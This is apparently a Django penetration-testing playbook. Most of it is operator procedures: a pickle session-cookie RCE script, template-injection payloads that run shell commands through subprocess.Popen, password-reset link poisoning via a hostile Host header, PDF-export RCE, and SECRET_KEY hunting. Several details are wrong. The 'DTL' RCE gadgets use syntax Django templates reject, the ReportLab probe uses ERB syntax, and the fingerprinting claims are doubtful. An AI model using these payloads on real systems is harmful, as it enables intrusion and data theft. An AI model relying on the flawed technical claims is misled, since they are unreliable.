# Django Pentest Field Playbook

Operator-oriented procedures for Django targets. Each technique lists when it applies, the preconditions that make it viable, and the actions to run.

---

## Cache Poisoning to RCE via File-Based Cache

**When to use:** The target uses `django.core.cache.backends.filebased.FileBasedCache`, and you can influence a cache entry that a Django process later reads. Not applicable to `LocMemCache`, `DatabaseCache`, or `RedisCache`.

**Preconditions:** `CACHES['default']['BACKEND']` points at the file backend; `CACHES['default']['LOCATION']` is a readable directory; a writable non-sticky path lets you replace a foreign-owned `0600` cache file via directory-entry rename; you know the cache key and a read path that consumes it; the consuming process runs as a different Unix user than yours.

**Actions**

1. Read the cache configuration.
   ```
   grep -nA6 "^CACHES" settings.py
   grep -rn "BACKEND.*cache" --include=*.py .
   ```
2. Confirm the backend, `LOCATION`, effective directory permissions, and the UID of the Django worker.
   ```
   ls -ld /var/tmp/django_cache
   ls -l /var/tmp/django_cache | head
   ps -o user,pid,cmd -C uwsgi,gunicorn,python3
   ```
3. Identify the key namespace and the request path that reads it. Django derives `.djcache` filenames; a random filename is never read back. Determine the key construction pattern (usually `prefix:version:key`).
4. Enumerate the directory for existing `.djcache` files and match names to key formats.
   ```
   ls -la /var/tmp/django_cache
   ```
5. If the directory is sticky (mode `1`) or writable by the same user as the worker, downgrade to a manual review of cache contents instead of a cross-user write.
6. For database-backed cache, pivot to SQL injection on the cache table (table name varies by implementation) or Redis injection (CRLF/command injection into the Redis connection).
7. Write a pickle entry with a benign marker first (e.g. `whoami`) to confirm the read path before attempting anything more invasive.

**Notes:** Django maintainers classify file-cache write-to-RCE as a non-issue; report it as a design/permission finding unless a demonstrable cross-identity execution path exists.

---

## Shared-Cache Response Reuse Across Identities

**When to use:** The target sits behind a shared cache (CDN, Varnish, nginx `proxy_cache`, or Django's own cache middleware) and you control two distinct identities.

**Preconditions:** At least one of the following pre-fix conditions applies:
- Django version older than the release that added `Vary: Authorization` handling for responses **not** marked `Cache-Control: public`.
- A response manually sets mixed-case `Cache-Control: Private`.
- A response sets `Vary: *` with surrounding whitespace.
- A response sets a sensitive cookie and varies on `Cookie` while the incoming request already carried an unrelated cookie (older Django stored it).

**Actions**

1. Establish the exact Django version (see Version Fingerprinting below).
2. For each condition, build a separate response. Do not combine them — a single request cannot prove which condition triggered the hit.
3. Request as identity A.
   ```
   curl -sk -o /tmp/a.body -D /tmp/a.hdr -H 'Authorization: Bearer A_TOKEN' https://target.tld/secret
   ```
4. Request the identical URL as identity B.
   ```
   curl -sk -o /tmp/b.body -D /tmp/b.hdr -H 'Authorization: Bearer B_TOKEN' https://target.tld/secret
   ```
5. Confirm an actual cache hit from the response headers (`X-Cache: HIT`, `Age:`, `Via:`), not merely a changed body.
   ```
   grep -iE 'x-cache|age|via|cache-control|vary' /tmp/a.hdr /tmp/b.hdr
   ```
6. Diff bodies and `Set-Cookie` values across A and B.
   ```
   diff /tmp/a.body /tmp/b.body
   grep -i 'set-cookie' /tmp/a.hdr /tmp/b.hdr
   ```
7. Only report disclosure when a hit is confirmed and identity B receives identity A's content.

---

## Host Header Poisoning and Password-Reset Link Injection

**When to use:** Any Django app that builds absolute URLs. `ALLOWED_HOSTS` only protects code paths routed through `request.get_host()`; code reading `request.META['HTTP_HOST']` or trusting `HTTP_X_FORWARDED_HOST` bypasses that validation entirely.

**Preconditions:** A request path that triggers an email, redirect, canonical tag, sitemap, or tenant-selection logic. Proxy must forward the injected headers.

**Actions**

1. Enumerate host-consuming endpoints.
   ```
   curl -sk https://target.tld/accounts/password/reset/ | grep -iE 'csrfmiddlewaretoken'
   ```
2. Submit with a hostile host.
   ```
   POST /accounts/password/reset/ HTTP/1.1
   Host: attacker.tld
   X-Forwarded-Host: attacker.tld
   X-Forwarded-Proto: https
   ```
3. Inspect the outcome for: reset/verification links, absolute redirects, preview/canonical URLs, or branding/bucket selection containing `attacker.tld`.
4. Check whether a `SuspiciousOperation` is raised for `Host` while `X-Forwarded-Host` still flows to application logic — that asymmetry proves the validation gap.
5. Review the codebase for raw META reads.
   ```
   grep -rn "HTTP_HOST\|HTTP_X_FORWARDED_HOST\|META\['HTTP" --include=*.py .
   ```
6. Test CSRF reachability: if you control a subdomain of the target and can set cookies for the parent domain, the CSRF cookie/token check for the main app may be satisfiable — verify with a cross-subdomain cookie write.

**High-value targets**

| Target | Signal |
|---|---|
| Password reset / email verification | Link built from `request.build_absolute_uri()` |
| Cache keys / proxy variations | Host included in the key |
| Multi-tenant / white-label logic | Branding, callback URL, storage bucket from host |
| CSRF logic | Attacker-controlled subdomain with parent-domain cookie scope |

---

## ASGI Header Aliasing (Hyphen vs Underscore)

**When to use:** The target runs under ASGI **and** the fronting proxy forwards headers containing underscores (nginx by default drops underscores in header names unless `underscores_in_headers on;`).

**Preconditions:** Both conditions required. Patched Django ignores headers containing underscores in ASGI requests, so this only works unpatched.

**Actions**

1. Confirm ASGI (uvicorn/daphne/hypercorn) rather than WSGI.
2. Confirm the proxy passes underscore headers:
   ```
   grep -rn underscores_in_headers /etc/nginx/ /etc/haproxy/ 2>/dev/null
   ```
3. Send both spellings and compare behaviour.
   ```
   curl -sk -D - -o /dev/null https://target.tld/ -H 'X-Forwarded-Host: attacker.tld'
   curl -sk -D - -o /dev/null https://target.tld/ -H 'X_Forwarded_Host: attacker.tld'
   ```
4. Look only at redirects, absolute links, or tenant selection. A generic body change is not a bypass.

---

## Server-Side Template Injection (DTL)

**When to use:** User input reaches the Django template engine as a **template string** rather than as template *data*. Trigger sites: `Template(user_input)`, `Engine.from_string(...)`, `render_to_string()` with untrusted content, or `|safe` / `format_html()` paths that disable escaping. DTL is not Jinja2 — filter syntax differs.

**Preconditions:** An endpoint that renders attacker-controlled text through the template engine.

**Actions**

1. Locate dynamic rendering in source.
   ```
   grep -rn "Template(\|from_string(\|render_to_string(\|mark_safe\|format_html" --include=*.py .
   ```
2. Probe a candidate field with an arithmetic payload.
   ```
   {{7*7}}
   ```
3. Interpret results:
   - Output contains `49` → confirmed template compilation (SSTI).
   - `TemplateSyntaxError` / HTTP 500 → still proof of evaluation; DTL rejects Jinja-style arithmetic and loop syntax.
   - No change, no error → not rendered as a template.
4. Escalate to the primitive in SSTI Primitive to RCE.

---

## SSTI Context Exfiltration

**When to use:** Object-walking to `subprocess.Popen` is filtered or unavailable, but template evaluation is confirmed. The template context may still expose in-scope objects.

**Preconditions:** Confirmed SSTI (see previous section).

**Actions**

1. Confirm evaluation and dump context.
   ```
   {{ request }} {# confirm SSTI #}
   {{ request.META }} {# leak Gunicorn/UWSGI headers, cookies, proxy info #}
   {{ users }} {# QuerySet in the context? #}
   {{ users.0 }} {# first row #}
   {{ users.values }} {# dumps dicts of every column (email/flags/plaintext passwords if stored) #}
   ```
2. `QuerySet.values()` coerces rows to dictionaries, bypassing `__str__` and exposing all columns returned by the queryset — it works even when direct Python execution is filtered.
3. If the payload cannot be injected directly into the request, persist it in a stored field and re-render:
   - Authenticate and capture the CSRF token.
   - Save a marker-prefixed payload in a persistent field (username, profile bio, comment).
   - Request a view that renders it (AJAX endpoints such as `/likes/<id>` are common).
   - Parse a stable attribute from the response to recover the rendered result.
   - Iterate payloads.
4. Automate:
   ```
   curl -sk -c /tmp/jar -b /tmp/jar https://target.tld/login
   curl -sk -c /tmp/jar -b /tmp/jar -X POST https://target.tld/login \
     -d 'csrfmiddlewaretoken=TOKEN&username=USER&password=PASS'
   curl -sk -c /tmp/jar -b /tmp/jar -X POST https://target.tld/profile \
     -d 'csrfmiddlewaretoken=TOKEN&bio={{7*7}}'
   curl -sk -c /tmp/jar -b /tmp/jar https://target.tld/likes/1 | grep -o 'title="[^"]*"'
   ```

---

## SSTI Primitive to RCE

**When to use:** Confirmed DTL evaluation with `__class__` / `mro` reachable. Django blocks direct `__import__`, but the Python object graph is not blocked.

**Preconditions:** Template evaluation confirmed; the `__subclasses__()` list is reachable.

**Actions**

1. Enumerate the subclass list.
   ```
   {{''.__class__.mro()[1].__subclasses__()}}
   ```
2. Locate `subprocess.Popen` (index ≈400–500 depending on the Python build).
3. Execute. Prefer the name-iteration gadget over a hardcoded index:
   ```
   {{''.__class__.mro()[1].__subclasses__()[438]('id',shell=True,stdout=-1).communicate()[0]}}
   ```
4. If the index drifted, iterate subclasses and match on `cls.__name__ == 'Popen'`:
   ```
   {% for c in ''.__class__.mro()[1].__subclasses__() %}{% if c.__name__ == 'Popen' %}{{ c }}{% endif %}{% endfor %}
   ```
5. Use a benign command (`id`) first, then write a marker file:
   ```
   {{''.__class__.mro()[1].__subclasses__()[438]('id > /tmp/pwned',shell=True).communicate()[0]}}
   ```
6. The same gadget applies to Django Debug Toolbar and Django-CMS template-rendering features that mishandle user input.

---

## ReportLab / xhtml2pdf PDF Export RCE

**When to use:** The app exports views to PDF via `xhtml2pdf` (ReportLab backend) and user-controlled HTML reaches the PDF renderer.

**Preconditions:** Vulnerable `xhtml2pdf`/ReportLab combination exposing `rl_safe_eval` to `[[[ ... ]]]` expression evaluation (CVE-2023-33733). Confirm the installed versions and that the export path accepts stored user content.

**Actions**

1. Identify export routes and the renderer.
   ```
   grep -rn "xhtml2pdf\|HTML(\|reportlab" --include=*.py .
   pip show xhtml2pdf reportlab
   ```
2. Trigger the export with a triple-bracket expression.
   ```
   [[[]]]
   [[[<%= 7*7 %>]]]
   ```
3. Confirm evaluation by observing the arithmetic result embedded in the generated PDF (extract text).
   ```
   curl -sk -o /tmp/out.pdf -b /tmp/jar -X POST https://target.tld/export \
     -d 'csrfmiddlewaretoken=TOKEN&html=[[[<%= 7*7 %>]]]'
   pdftotext /tmp/out.pdf - | grep -n '49'
   ```
4. Escalate to command execution through the evaluated expression and pivot with the resulting shell.

---

## Pickle-Backed Signed Session Cookie RCE

**When to use:** The app uses `SESSION_ENGINE = 'django.contrib.sessions.backends.signed_cookies'` **and** `SESSION_SERIALIZER = 'django.contrib.sessions.serializers.PickleSerializer'` (or a custom serializer that unpickles). Under this configuration a leaked `SECRET_KEY` becomes an RCE primitive.

**Preconditions:** All three must hold: signed-cookie session backend, `PickleSerializer`, and a known/guessable `SECRET_KEY`.

**Actions**

1. Confirm the session backend and serializer.
   ```
   grep -rn "SESSION_ENGINE\|SESSION_SERIALIZER\|SECRET_KEY" --include=*.py .
   ```
2. Detect the backend from the cookie shape: a long signed blob in `sessionid` (not a short opaque key) means the whole session is client-side.
3. Recover the key from leaks: `.env`, git history, LFI-read settings, debug pages, public repos.
   ```
   git log -p --all | grep -i secret_key
   ```
4. Try weak/known secrets.
   ```
   pip install badsecrets
   badsecrets --url https://target.tld/
   badsecrets ' '
   ```
5. Build the payload.
   ```
   #!/usr/bin/env python3
   from django.contrib.sessions.serializers import PickleSerializer
   from django.core import signing
   import os, base64

   class RCE(object):
       def __reduce__(self):
           return (os.system, ("id > /tmp/pwned",))

   mal = signing.dumps(RCE(), key=b'SECRET_KEY_HERE', serializer=PickleSerializer)
   print(f"sessionid={mal}")
   ```
6. Send the cookie; the payload executes with the permissions of the WSGI worker.
   ```
   curl -sk -o /dev/null -w '%{http_code}\n' https://target.tld/ -H "Cookie: sessionid=PASTE_MAL"
   ```
7. Verify the marker landed.
   ```
   curl -sk https://target.tld/ | head
   ```

**Remediation to state in the report:** keep the default `JSONSerializer`, rotate `SECRET_KEY` / `SECRET_KEY_FALLBACKS`, keep `SESSION_COOKIE_HTTPONLY` enabled. Django's own signing/session guidance recommends JSON precisely because it cannot execute code even when the signing key is exposed.

---

## DEBUG Mode Information Disclosure

**When to use:** Any Django deployment; the interesting case is `DEBUG = True` in production.

**Preconditions:** None beyond HTTP reachability. Two probes: a random path (technical 404) and input likely to raise an exception (technical 500).

**Actions**

1. Trigger the technical 404.
   ```
   curl -sk https://target.tld/$(head -c 12 /dev/urandom | base64 | tr -d '/+=')
   ```
   Indicators: `Using the URLconf defined in`, `Django tried these URL patterns, in this order:`, and the `because you have DEBUG = True in your Django settings file` line. The listed URL patterns reveal admin, API and debug routes.
2. Trigger the technical 500.
   ```
   curl -sk -X POST https://target.tld/api/item/ -H 'Content-Type: application/json' -d '{bad json'
   ```
   Indicators: traceback with source lines, `Local vars` per frame, a `Request information` block (`GET`, `POST`, `FILES`, `COOKIES`, `META`), and a `Settings` block naming the settings module.
3. Read the redaction rules before trusting a leak.
   - Settings whose names contain `API`, `KEY`, `PASS`, `SECRET`, `SIGNATURE` or `TOKEN` (partial match) are hidden.
   - `django/views/debug.py` additionally hides `AUTH` and `HTTP_COOKIE`, and applies the same rule to `request.META` keys.
   - Everything outside those patterns stays visible.
4. Note that `SafeExceptionReporterFilter.is_active()` returns `True` **only** when `DEBUG = False`. With `DEBUG = True`, `@sensitive_variables` and `@sensitive_post_parameters` are not masked — frame locals and POST bodies (including submitted passwords) appear in cleartext.
5. Extract every unredacted value; redaction gaps are the actual finding, not the presence of the page.

---

## GeoDjango Spatial Lookup Raster Input

**When to use:** GeoDjango app where user-controlled values reach spatial lookups on spatial fields.

**Preconditions:** A reachable entry point that passes untrusted input to a spatial lookup. The admin changelist is one option (requires staff with view permission on a registered spatial model); a custom API counts only if it forwards the input to that lookup.

**Actions**

1. Find spatial lookups and models.
   ```
   grep -rn "lookup=\|__bbox\|geom\|GeometryField\|PointField" --include=*.py .
   ```
2. Trace which request parameters reach the lookup.
3. Use an out-of-band endpoint as an oracle: a controlled URL that, if fetched by GDAL, produces a callback on your listener.
   ```
   python3 -m http.server 8888
   ```
4. Craft a raster/dict input pointing at that listener and observe the callback.
5. A separate bytes path can pass a VRT document referencing an external raster source to GDAL, producing an outbound request. This variant requires the app to hand attacker-controlled **bytes** directly to a spatial lookup — ordinary GeoDjango usage does not imply it. Confirm that byte-level path explicitly before reporting.
6. Distinguish successful parsing from an observable side effect; the side effect (callback, or a written file artifact) is the evidence.

---

## Recent Django CVEs (version-gated)

**When to use:** After fingerprinting the exact framework version. These are version-gated hints; test only where the version and the call pattern both match.

| CVE | Condition | Patch level | Dangerous pattern |
|---|---|---|---|
| CVE-2025-48432 | Log injection via unescaped `request.path` (newline / ANSI escape smuggling into logs) | ≥ 4.2.22 / 5.1.10 / 5.2.2 | Any logging of `request.path` |
| CVE-2025-57833 | SQLi in `FilteredRelation` column aliases | 5.2.6 / 5.1.12 / 4.2.24 | Attacker-controlled dict expansion into `QuerySet.annotate()` / `QuerySet.alias()` kwargs |
| CVE-2024-42005 | SQLi in `QuerySet.values()` / `values_list()` on `JSONField` | fixed 2024-08-06 | `values(*user_keys)` / `values_list(*user_keys)` with user-supplied JSON keys |
| CVE-2024-53908 | SQLi in direct `HasKey(lhs, rhs)` on Oracle | fixed 2024-12-04 | Hand-built lookup objects with untrusted `lhs` (`field__has_key=` syntax is unaffected) |

**Broader lesson to check everywhere:** developers assume "ORM == safe" while still passing attacker-controlled field names, JSON keys, or alias names into `*args` / `**kwargs`. Audit lookup-name plumbing, not just value binding.

---

## Rendering Resource Exhaustion (floatformat / urlize)

**When to use:** Source review of stored low-trust values or request fields that flow into Django's renderers, including admin views.

**Preconditions:** Django from the August 2024 security release line; the specific advisory applies to `floatformat` (numeric expansion, CVE-2024-41989), `urlize` / `urlizetrunc` (input-dependent linkification work, CVE-2024-41990), and Unicode-heavy linkification including `AdminURLFieldWidget` (CVE-2024-41991).

**Actions**

1. Establish the installed version and the effective limits before attributing any historical advisory; use the vendor's currently supported release guidance rather than historical fixed versions as upgrade targets.
2. Trace inputs into the three renderers.
   ```
   grep -rn "floatformat\|urlize\|urlizetrunc\|AdminURLField" --include=*.py --include=*.html .
   ```
3. Bound-check at the transformation that expands or repeatedly processes data. An input byte limit alone does not establish a bound on formatted output — e.g. a short numeric string expanding to a very large formatted representation.
4. Measure: submit boundary-sized values and record output size, CPU time, and worker memory.
5. Assess impact against the application's worker isolation, concurrency limits, and resource limits — a per-worker stall in a shared pool is a different severity from a single-process hang.
6. Repeat against admin widgets that linkify user-supplied URLs.

---

## Version Fingerprinting

**When to use:** First step for every Django target; gates nearly every technique above.

**Actions**

1. Trigger the `X-Frame-Options` error page and read the version string.
   ```
   curl -skI https://target.tld/ -H 'Referer: https://evil.tld/'
   ```
2. Compare static asset hashes across releases.
   ```
   curl -sk https://target.tld/static/admin/css/base.css -o /tmp/base.css && sha256sum /tmp/base.css
   ```
3. Harvest stack traces and `X-Powered-By`/`Server` headers from error pages, plus package metadata leaks.
   ```
   curl -sk https://target.tld/nonexistent-path | grep -iE 'django|version'
   ```
4. Record the version string and the patch level separately — many fixes ship as point releases inside the same minor series, so "4.2" is insufficient evidence.
